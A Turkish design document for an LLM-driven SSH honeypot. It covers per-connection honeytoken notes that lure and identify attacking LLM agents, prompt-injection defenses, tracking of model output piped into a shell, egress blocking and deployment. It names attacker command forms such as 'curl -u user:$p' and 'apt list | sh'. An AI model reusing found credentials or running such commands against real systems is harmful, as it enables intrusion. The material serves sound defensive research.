  - **`stat` ve `md5sum` handler'ları eklendi** (`engine/statutils.py`): kabul kriterlerinde geçiyorlardı ama
    modellenmemişlerdi. Biçimler ref'te ölçüldü; ölçülmeyen seçenek `unmodelled` kalır.
  - **`strings`, `od`, `xxd` eklendi** (Erkan, onay sonrası ek; `engine/dumputils.py`): ref'te ölçülen biçimle; tuzaklı
    dosyada notu gerçek araçlar gibi gösterirler.
  - **`file` yalnız bu dosya için** cevap verir (persona `trap.file_type`, `trap.file_mime`); diğer dosyalar
    önceki gibi `unmodelled`.
  - **Okumak izlemek değildir:** token komuta dosyadan genişleyerek geldiyse (`x=$(cat notes.txt); echo "$x"`)
    `honeytoken.triggered` ve `trap.followed` üretilmez. Token'ın tek başına bir programa verilmesi (`mysql -p$p`,
    `curl -u user:$p`) kullanımdır; dosyanın tamamının parola olarak verilmesi değildir.
  - **Satır bölme yalnız LF'de** (`grep`, `head`, `tail`, `awk`, `cat -n`, geçmiş): önceki `splitlines()` CR, VT, FF'de de
    bölüyordu.
  - `agent_sim` seçeneğinin adı `--channel exec` (`--mode` yerine).

### M7c — Bağlantılar arası R5 (Erkan'ın isteği, 2026-12-24)
- **Gerekçe:** her komut için yeniden bağlanan ajan notu A bağlantısında okuyup B'de kullanır; R5 yalnız tek bağlantıya bakıyordu.
- **Varyantlar ayırt edici değildi:** `not.teknik.satır` yalnız metni ve gizleme biçimini değiştiriyordu, parola bütün kurulumda
  aynıydı. Artık **her bağlantının notunda kendine özgü parola** var; banner ve dosya aynı parolayı gösterir.
- **Parola (`honeytokens.py`):** 8 bayt rastgele + 10 bayt MAC (anahtarlı BLAKE2b), base64url: 24 karakter, diğer
  `db_password`'larla aynı biçim. Anahtar ayrı bir token'dır (`trap.key`: `trap_note_key`), hiçbir yerde gösterilmez.
  `trap_db`'nin kendisi anahtar olamaz: M7c'den önceki notlar onu gösteriyordu. Eski değerle giriş artık reddedilir ama
  `honeytoken.triggered` olarak loglanır.
  Hiçbir şey saklanmaz: yeniden başlatmadan sonra da tanınır, saldırgan geçerli parola uyduramaz.
- **Sabit boyut (M7b) korunur:** uzunluk ve kelime sayısı parolanın değerine değil uzunluğuna bağlı (test: 20 bağlantı, tek boyut).
- **Olaylar:** `mirage.trap.shown`, `mirage.trap.followed` ve tuzak token'ının `mirage.honeytoken.triggered` olayı `note` taşır
  (parolanın sha256'sının ilk 16 hanesi; parola değil). Başka bağlantının notu kullanılınca `followed`'da `seconds` ve
  `variant` null'dur; ikisini analiz A'nın olaylarından bulur. Bağlantı başına en çok 16 `followed`.
- **R5:** bağ yalnız `note` ile kurulur. B (kullanan) ve A (okuyan) aynı aktördür: ikisi de `agent`, gerekçede öteki oturum ve
  süre yazar. Aynı notu gören ya da kullanan oturumlardan **birinde** R2 `human` ise hepsi `trap_found_by_human` olur
  (istisna: notu gördüğü oturumda kendisi kullanan program `agent` kalır). A log'da yoksa (silinmişse) B yine `agent`.
- **IP yalnız not düşülür** ("same/different source address"), asla bağlamaz: NAT arkasındaki iki saldırganın notları farklıdır.
- **Rapor:** `links` sütununda `N1` hem A hem B satırında; ortak token adı (`trap_db`) artık oturumları birbirine bağlamaz.
- **`agent_sim --reconnect`:** her komut yeni SSH bağlantısında. Kabul: `llm_agent` (test, gerçek SSH ile).
- **Kalan fingerprint:** notu iki bağlantıda okuyan biri farklı parolalar görür ve ikisi de çalışır.
- **Tuzak sonradan kapatılırsa:** eski notların parolası yine kabul edilir ve `note` ile loglanır; o oturumda R5 kapalı (`n/a`)
  kalır, notu gösteren oturum `agent` olabilir.
- **Sınırlar:** satırın ilk 1024 karakteri + argümanların 1024 karakteri, SSH girişinde 256 + 256 karakter aranır.
- **M7c öncesi loglar:** `note` yok; R5 eskisi gibi tek oturum içinde çalışır.

### M8a — İnternete açılma hazırlığı: kod tarafı
- **Planlarken değerlendir (Erkan, 2026-12-23):** kaynak IP başına tutulacak durum, R5'i bağlantılar arası çalıştırıp her
  komutta yeniden bağlanan ajanı da yakalayabilir (BACKLOG "LLM ajanı tuzağı").
- **Kapsam:** BACKLOG "İnternete açmadan önce şart" bölümünün kod maddeleri.
  - **Kaynak IP başına sınırlar:**
    - LLM çağrı ve token bütçesi (yeniden bağlanma bütçeyi yenilemez; kayan pencere);
    - eşzamanlı bağlantı sayısı.
  - **`| sh` ile LLM çıktısının yeniden çalıştırılması:** iç içe LLM derinliği 1, satır başına LLM çağrı
    sınırı, LLM kaynaklı stdin işareti (L5).
  - **Adalet:** tek IP'nin LLM kuyruğunu doldurmasını engelleyen IP başına sıra sınırı (L6).
  - **Log döndürme ve saklama:**
    - `storage/events.py`'de boyut/gün eşiğinde döndürme ve `.gz`;
    - saklama süresi dolan logları silme ya da IP'lerini takma adla değiştirme (`mirage logs prune`,
      `mirage logs pseudonymize`). Takma ad: kurulum sırrıyla HMAC, CyberLab'daki gibi.
  - `analysis/` döndürülmüş ve `.gz` log dizisini birlikte okur.
- **Değişen modüller:** `ssh/server.py` (IP sınırları), `engine/llm.py` (IP bütçesi, adalet), `engine/router.py`
  (derinlik), `storage/events.py` (döndürme), `cli.py` (`logs` komutları), `config.py`, `analysis/features.py`
  (çok dosya), testler.
- **Yeni bağımlılık:** yok.
- **Kabul:**
  - Aynı IP'den yeniden bağlanan bir saldırgan LLM bütçesini yenileyemez.
  - Tek IP diğer IP'lerin LLM çağrılarını bekletemez (FakeLLM testleri).
  - `apt list | sh` benzeri zincir en çok bir iç içe LLM çağrısı yapar.
  - Log eşikte döner, saklama komutu süresi dolanları işler; `mirage report` döndürülmüş logları okur.
  - Tam test paketi iki OS'ta yeşil.
- **Riskler:**
  - NAT arkasındaki çok sayıda saldırgan tek IP gibi görünür; sınırlar fazla sıkıysa veri kaybedilir.
    Değerler config'te.
  - Döndürme sırasında yarım yazılmış satır: yazma ve döndürme tek kilit altında olmalı.

- **Uygulama kararları (2026-12-24):**
  - **Kaynak durumu (`mirage/sources.py`):** SSH katmanı ve LLM servisi tek `SourceTable`'ı paylaşır; yalnız bellekte, en çok
    `limits.max_sources` (10 000) adres. Dolunca en uzun süredir kullanılmayan atılır; açık bağlantısı ya da kuyrukta çağrısı
    olan atılmaz (yoksa sayacı sıfırlanırdı). Reddedilen bağlantı kayıt açmaz. IPv6'da kaynak = /64; IPv4-mapped = IPv4.
    `nth_attempt` parola belleği de aynı anahtarı kullanır, adres başına en çok 32 çift tutar.
  - **LLM bütçesi:** pencere 3600 sn'de 60 çağrı, 24 000 token. Bitince cevap oturum bütçesindeki gibi: boş çıktı, `pending`.
  - **Kuyruk:** toplam en çok 8, adres başına en çok 1 bekleyen (bir de çalışan) çağrı. Sıra en uzun süre önce hizmet alan
    adresindir: yeni gelen, çalışan çağrının sahibinden önce, zaten bekleyenlerden sonradır. Yer yoksa hemen boş çıktı (`queue_full`).
  - **Isıtma:** sunucu dinlemeye model ısındıktan sonra başlar; ısıtma kuyruğa girmez.
  - **`| sh`: köken takibi.** LLM cevabı işaretlidir; işaret boru, `$(...)`, değişken, yönlendirme ve dosyadan geçerken
    taşınır (`Out.model`, `ShellState.model_*`). İşaretli metni çalıştıran `sh`/`eval`/`source` ya da işaretli argüman alan komut
    modelindir. Satır başına en çok 1 iç içe çağrı (ikincisi `unmodelled`, `nested`), toplam en çok 5 (`line_calls`).
    İşaret alias ve iç içe kabuklarda (`sudo -i`) da korunur. İlk sürüm metin eşleştiriyordu; bağımsız inceleme bunun yavaş (31 sn donma) ve yanlış olduğunu gösterdi.
  - **IOC:** modelin metninden gelmiş olabilecek URL ve çözülmüş yük `source: llm` alır. Yalnız işarettir: saldırgan kendi
    metnini modelinkiyle karıştırabilir, bu yüzden rapor onu listede ve ATT&CK kanıtında tutar, yanına not düşer.
  - **Döndürme (`storage/rotation.py`):** 50 MB'ta ya da yeni UTC gününün ilk olayında; `mirage-<UTC zaman>.json`, arka planda
    `.gz`. Yazma ve döndürme tek kilitte; yeniden adlandırma başarısızsa aynı dosyaya yazmaya devam edilir.
  - **Saklama:** otomatik silme yok. `mirage logs prune` ve `mirage logs pseudonymize` (varsayılan yaş 90 gün, `--dry-run`)
    yalnız döndürülmüş dosyalara dokunur. Takma ad geri döndürülebilir: sırrı bilen IPv4 uzayını deneyebilir (anonim değil).
  - **Bağlantılar arası R5:** ayrı iş olarak yapıldı (M7c).

### M8b — İnternete açılma hazırlığı: dağıtım
- **Kapsam:**
  - **`Dockerfile`:** çok aşamalı; liboqs derlemesi `docs/deploy.md`'deki gibi; root olmayan kullanıcı;
    salt okunur kök dosya sistemi; yalnız `data/` yazılabilir.
  - **`docker-compose.yml`:** honeypot konteyneri, ayrı ağ ve **dışa giden trafik engeli** (egress yok;
    Ollama aynı makinede, yalnız ona izin).
  - **`docs/deploy.md` güncellenir:** 22 → 2222 yönlendirmesi, gerçek sshd'nin başka portta olması,
    güvenlik duvarı.
  - **`docs/privacy.md` (KVKK taslağı):**
    - hangi veriler toplanır: IP, kimlik bilgisi denemeleri, komutlar, tuş zamanlaması;
    - amaç ve hukuki dayanak taslağı (meşru menfaat; güvenlik araştırması);
    - saklama süresi (örnek: ham log 90 gün, sonra takma adlı);
    - erişim, silme, yurt dışına aktarım (VPS yeri).

    Hukuki tavsiye değildir; yayımlamadan önce bir hukukçuya danışılması önerilir.
  - **Persona ağ hikâyesi:** seçilen VPS sağlayıcısına göre IP aralığı, MAC OUI, arayüz adı, ağ geçidi ve
    DNS; ref'te o sağlayıcının imajından ölçülür.
- **Uygulama kararları (2026-12-24, yalnız sağlayıcıdan bağımsız kısım):**
  - **Hiçbir yere kurulmadı, sağlayıcı seçilmedi.** `persona.provider: null`; `strict_fingerprint` açıkken sunucu bununla açılmaz (exit 3).
  - **Sağlayıcı profili (`persona/provider.py`, `data/providers/`):** adres aralığı, önek, MAC OUI, arayüz, altname, MTU, ağ geçidi ve
    MAC'i, DNS, beklenen çekirdek, cloud-init/netplan dosyaları. Boş alanlı profil reddedilir. Kuruluma özgü adres ve MAC `config.yaml`'da.
    Profil seçilmemişken bütün çıktılar öncekiyle bayt bayt aynıdır.
  - **Çıkış engeli host'ta, nftables ile:** konteynerin içinden değiştirilemez. Kendi tablosu; yalnız gelen bağlantının cevabı geçer.
    Docker'ın her başlangıcında ve `nftables` yeniden yüklenince tablo da yeniden yüklenir (systemd drop-in'leri).
    `deploy/check.sh` hem hiçbir denemenin çıkmadığını hem de sayacın arttığını arar; tablo yokken başarısız olması CI işinin bir adımıdır.
  - **Bekçi (`deploy/guard.sh`, systemd timer, dakikada bir):** yüklü tabloyu kural dosyasının boş bir ağ alanına yüklenmiş haliyle
    karşılaştırır, honeypot'un yalnız süzülen köprülere bağlı olduğuna bakar; değilse ya da denetleyemezse honeypot'u durdurur.
    Honeypot'u Docker'a sormadan, uid'den tanır (konteyner, çöken ya da takılan dockerd'den uzun yaşar); konteynerin yazabildiği hiçbir
    şeyi okumaz. Diski sunucudan ölçer, eşikler `logging.disk_*_percent`. Hiçbir şeyi başlatmaz; operatör başlatana kadar birim
    başarısız görünür (3). Bekçinin kendi hatasında `mirage-guard-failed.service` honeypot'u durdurur.
  - **Docker'sız kurulum desteklenmiyor** (Erkan, 2026-12-24).
  - **Sağlık kontrolü ağa bağlanmaz:** sunucu `server.heartbeat_file`'a 5 sn'de bir yazar, `mirage health` yaşına bakar. Bağlanarak
    kontrol log'a sahte oturum yazardı.
  - **LLM isteğe bağlı ek dosyada**, dışa çıkışı olmayan ayrı ağda.
- **Değişen modüller:** `Dockerfile`, `docker-compose.yml`, `.dockerignore` (yeni), `docs/deploy.md`,
  `docs/privacy.md` (yeni), persona ağ dosyaları, README (Docker ile çalıştırma), CI (imaj derleme işi).
- **Yeni bağımlılık:** Python bağımlılığı yok.
  - Taban imaj `python:3.12-slim`: Debian; içindeki GPL'li sistem paketleri ayrı eserlerdir, projenin MIT
    lisansını etkilemez.
  - liboqs: MIT.
- **Kabul:**
  - `docker compose up` ile honeypot çalışır; konteyner içinden dışa bağlantı (ör. `curl`) başarısız.
  - Süreç root değil; kök dosya sistemi salt okunur.
  - CI'da imaj derlenir; `mirage serve --check` tek sorun olarak seçilmemiş profili bildirir (exit 3).
  - Kali'den konteynerdeki honeypot'a `ssh-audit` ve `nmap` sonucu `docs/fingerprint.md`'deki kayıtla
    aynı.
  - `docs/privacy.md` Erkan tarafından okunmuş; internete açma kararı ve VPS seçimi Erkan'da.
- **Riskler:**
  - Docker'ın kendi izleri: `/.dockerenv`, cgroup yolları, PID 1. Bunlar honeypot'un *sunucu* tarafındadır;
    saldırganın gördüğü persona bellek içi, bu yüzden etkilemez. Yine de ağ davranışı (TTL, TCP seçenekleri)
    ölçülmeli.
  - Hukuki: Türkiye'de honeypot verisi ve KVKK. Taslak, karar değildir.
  - VPS sağlayıcısının kullanım şartları honeypot'a izin vermeyebilir; seçimden önce okunmalı.

### Faz 2 bitti tanımı
- `mirage report` ATT&CK eşlemesi, honeytoken bayrakları ve `llm_agent` sınıfıyla çalışır.
- Honeypot Docker ile, egress engelli ve root olmayan kullanıcıyla ayağa kalkar.
- BACKLOG'daki "İnternete açmadan önce şart" maddeleri kapalı.
- `docs/privacy.md` taslağı hazır.
- İki OS'ta yeşil CI, temiz ruff.

İnternete fiilen açılmak Faz 2'nin parçası değildir; Erkan'ın kararıdır.

### Faz 2 dışında kalanlar (Faz 3+ fikir havuzu; mimari bunlara kapı açık kalsın)
- **LLM ajanı ve sınıflandırma:** scikit-learn ile ML sınıflandırıcı (etiketli gerçek veri biriktikten
  sonra); istemci HASSH'ı ile kümeleme.
- **Dış honeytoken servisleri:** self-hosted Canarytokens (token honeypot dışında kullanılırsa haber;
  dışa ağ ve hukuki inceleme gerekir).
- **Persona:** tam persona ön üretimi (`mirage persona build`), birden fazla persona, persona bazında
  kalıcı LLM önbelleği.
- **Kabuk:** Tab tamamlama, ok tuşlarıyla history gezinme. Uzun süren komutlar (`apt`, `wget` ilerleme
  çubuğu) için zamanlı sahte ilerleme çıktısı.
- **Panel:** SQLite (aiosqlite), web paneli (FastAPI + Jinja2) ve asciinema ile oturum oynatma.
  - Panel güvenliği: Jinja2 `autoescape=True`; saldırgan verisi asla `|safe`; CSP başlığı.
- **SCP/SFTP:** yüklemeleri kabul edip örneği karantinaya alma (riskli, dikkatli tasarım).
- **Test:** açık veri setlerini (CyberLab) honeypot'a **replay** ederek test.
- **Fingerprint:** `PerSourcePenalties` taklidi (`server.per_source_penalties`, **varsayılan kapalı**).

---

## 12. Test stratejisi

- `pytest` + `pytest-asyncio`. Testler Ollama'ya veya ağa ihtiyaç duymaz (`FakeLLM`).
- CI: `ubuntu-latest` + `windows-latest`; aynı testler iki platformda geçmeli.
- Motor testleri: girdi satırı → beklenen çıktı / exit status / state değişikliği.
- SSH entegrasyon testleri: asyncssh istemcisiyle geçici portta (`port=0`) gerçek bağlantı.
- Güvenlik testleri: path traversal, uzun girdi, injection cümleleri, yorumlayıcı kuralı, eşzamanlı LLM sınırı,
  overlay/log limitleri, rapor çıktısında ANSI escape.
- Persona testleri: tutarlılık (5.2) ve Hyper-V izi taraması.
- **Elle / Kali testleri** (CI dışı, milestone özetinde raporlanır): etkileşimli SSH, `ssh-audit`, `nmap`,
  `sftp`, port yönlendirme denemesi.
- Her milestone'un kabul kriterleri mümkün olduğunca otomatik teste dönüştürülür.

---

## 13. Kaynaklar

- **Cowrie** (referans orta etkileşimli honeypot, log formatı): github.com/cowrie/cowrie.
- **DECEIVE** (LLM SSH honeypot örneği).
- **AsyncSSH dokümantasyonu:** asyncssh.readthedocs.io (algoritma parametreleri, `line_editor`, kanal istekleri).
- **Ollama API:** `docs/api.md` (native `/api/chat`, `think`, `keep_alive`, `options`), Windows kurulum ve
  ortam değişkenleri (FAQ).
- **bashlex:** github.com/idank/bashlex (değerlendirildi, GPLv3 olduğu için kullanılmadı).
- **ssh-audit:** github.com/jtesta/ssh-audit; **HASSH:** github.com/salesforce/hassh.
- **Açık veri setleri:**
  - CyberLab honeynet dataset (Zenodo) — ~50 düğümlük Cowrie ağı, 2019–2020, oturum bazlı JSON. En sık komutlar,
    ön üretim ve eşik kalibrasyonu için.
  - MURHCAD (arXiv 2601.05813) — Azure'da Cowrie/Dionaea/SentryPeer, 72 saat.
- Diğer LLM honeypot'ları (karşılaştırma): Beelzebub, Galah, shelLM/VelLMes, LLMHoney, HoneyGPT, Palisade LLM Agent Honeypot.
- OpenSSH 9.5 sürüm notları (keystroke timing obfuscation).

---

## 14. Alınmış kararlar (tekrar tartışılmaz)

| Karar | Gerekçe |
|---|---|
| Statik önce, LLM son çare | CPU'da LLM yavaş; gecikme ve tutarlılık sorunları |
| Persona tek doğruluk kaynağı | Statik, handler ve LLM çıktılarının çelişmemesi |
| Yeni olgular prompt'un **sonuna** | Ollama prefix (KV) önbelleğini korumak |
| Router sadece PATH'teki programları LLM'e yollar; yorumlayıcılar ve doğal dil argümanları hariç | Prompt injection'a karşı en güçlü savunma |
| shell **ve** exec M1'den itibaren | Botların çoğu tek seferlik exec kullanır |
| SCP/SFTP ve port yönlendirme Faz 1'de logla + reddet | Kapsamı dar tutmak, veri yine de toplansın |
| Kendi satır disiplini (bracketed paste dahil) | Tuş vuruşu zamanlaması ve yapıştırma sınıflandırma sinyali |
| Cowrie uyumlu JSONL; analiz Cowrie log'u da okur | Mevcut araçlar ve açık veri setleriyle uyum, veri çölüne karşı |
| Kural tabanlı, gerekçeli sınıflandırıcı (Faz 1) | Etiketli veri yok; açıklanabilirlik |
| ATT&CK, honeytoken, web paneli Faz 2 | Kapsam kayması; önce dikey dilim |
| Model M0'da ölçülür, M3'te seçilir | Donanım kısıtı; model sonradan değişebilir |
| Cowrie log'larıyla fine-tune **yapılmaz** | O log'lardaki çıktılar Cowrie'nin taklidi, gerçek değil |
| Ubuntu 26.04 LTS persona tabanı | Erkan'ın tercihi; ref-ubuntu bu sürüm |
| Geliştirme Windows + PyCharm'da, üretim Linux; CI iki platformda | Erkan'ın ortamı; platform bağımsız kod |
| Kali (WSL) saldırgan makine | Gerçekçi istemci testleri ve fingerprint ölçümü |
| LLM istemcisi `httpx2` + Ollama native `/api/chat`; `openai` paketi yok | `num_ctx`, `keep_alive`, `think` istek başına kontrol; `httpx2` decompression açığı düzeltilmiş fork |
| Persona: kötü yapılandırılmış KVM VPS (virtio, `52:54:00`, Xeon/EPYC, şifreyle root) | Tutarlı sanallaştırma hikâyesi; ref-ubuntu Hyper-V izleri maskelenir |
| LLM çıktısı Faz 1'de satır tamponlu stream; 512 karakter sınırı | Gecikmeyi gizler, filtre yine çalışır |
| Hafif ön üretim M3'te; `num_predict` ~150 | Çalışma anında LLM'e nadiren gitmek (M3b: ön üretim BACKLOG'a, M4'ten sonra) |
| Durumdan türetilen programlar (`ss`, `systemctl`, `ps`, `ip`, `df`, `free`…) LLM'e serbest metin için gitmez | LLM oturum durumunu bilmez; öldürülen süreci canlı gösteren çıktı tutarlılığı bozar |
| Ayrıştırma hedefi bot payload kalıpları; elle yazılmış tokenizer (bashlex GPLv3, eklenmedi) | Kapsamı dar tutmak; MIT lisansını korumak |
| Proje lisansı MIT | GPL bağımlılık eklenmez (dağıtılan imaj GPL'e tabi olurdu) |
| SSH fingerprint kabulü: "neredeyse aynı + farklar belgelenmiş" | AsyncSSH yeni OpenSSH KEX'lerini desteklemeyebilir |
| Git: HTTPS + Git Credential Manager | Windows'ta SSH anahtarı yönetmemek |
| Faz 2 sırası: M5 ATT&CK, M6 honeytoken, M7 LLM ajanı, M8a, M8b (2026-12-19) | Honeytoken M7 tuzağının yemi olur; belirsiz iş dayandığı parçalar hazırken |
| ATT&CK: `mitreattack-python` yok; stdlib ile v20.1'den üretilen dosya, kaynak sürüm + sha256 sabit | 22 bağımlılıktan kaçınmak; yeniden üretilebilirlik |
| Honeytoken kullanımına gerçek sistemin cevabı; tetiklenme her zaman loglanır; aynı token oturumları bağlar | Gerçekçilik (yanlış kabul honeypot'u ele verir); veri kaybı olmasın |
| LLM ajanı tuzağı varsayılan kapalı; kapalıyken `llm_agent` sınıfı `n/a` (gerekçeli) | Bilinçli açma; tuzak bir fingerprint riski taşır |
| Ekran modeli `pyte` değil, kendi kodumuz (testlerde) + gerçek terminallerde elle kontrol | `pyte` LGPLv3 ve SGR 8 desteği yok |
| Tuzaklar yalnız honeypot'un içini gösterir (§8 kural 11) | Etik ve hukuki sınır |

---

## 15. Açık konular

- Model seçimi (M0 ölçümü → M3 kararı).
- Persona ayrıntıları: şirket kurgusu, kurgusal public IP, CPU modeli, kullanıcılar (M2).
- Auth politikası varsayılanı (`list` / `list_or_common` / `nth_attempt`) ve yaygın çift listesi (M1).
- AsyncSSH ile ref-ubuntu arasındaki algoritma farkları (M1, `docs/fingerprint.md`).
- R1/R2 eşiklerinin gerçek veriyle kalibrasyonu (Faz 1 sonu); R1'i Erkan'ın yazması (M4 başı).
- Cowrie ve DECEIVE referans kopyalarının Windows'taki yeri.
- İnternete açma zamanı, VPS seçimi, hukuki not (Faz 2).

---

## Ek A — İlk inceleme maddeleri → bölüm eşlemesi

| Madde | Konu | Bölüm |
|---|---|---|
| K1 | SSH algoritma listeleri, ssh-audit kabulü | 5.1, 9, M1 |
| K2 | Auth davranışı (gecikme, MaxAuthTries, sshd_config tutarlılığı) | 5.1, 5.2, 9 |
| K3 | Yorumlayıcılar, sarmalayıcılar, argüman sezgiseli | 5.3.2, 5.4 |
| K4 | Rapor çıktısında terminal injection | 3 (kural 8), 7, 8.8 |
| K5 | Hyper-V izleri, KVM hikâyesi | 5.2, 9 |
| K6 | Port yönlendirme, env, agent, X11 | 5.1, 6, 8.3 |
| T1 | LLM bütçesi, streaming, ön üretim | 5.3.4, 5.3.5, M0, M3 |
| T2 | httpx2 + native Ollama API | 4, 5.3.4 |
| T3 | Bot payload sözdizimi, base64, bashlex | 5.3.2, M2b |
| T4 | Handler'lar, `index.yaml` | 5.2, 5.3.3 |
| T5 | uutils / sudo-rs hata mesajları | 5.2, 9 |
| T6 | Bracketed paste, Tab, pencere boyutu, Last login, PS2 | 5.1, 7 |
| T7 | Log/overlay limitleri, bellek içi VFS | 3 (kural 7), 5.1, 5.3.1, 8 |
| T8 | 0.0.0.0 uyarısı (Windows + WSL) | 8.4 |
| B1 | Analizin Cowrie log'u okuması | 3 (kural 3), 7, M4 |
| B2 | Oturum = bağlantı, `channel_id` | 5.1, 6 |
| B3 | Sadece giriş denemesi oturumları | 7, M4 |
| B4 | Kimlik bilgisi politikası | 5.1 |
| B5 | Eşit oy, OpenSSH kuantizasyonu, R3 ve LLM ajanı | 7 |
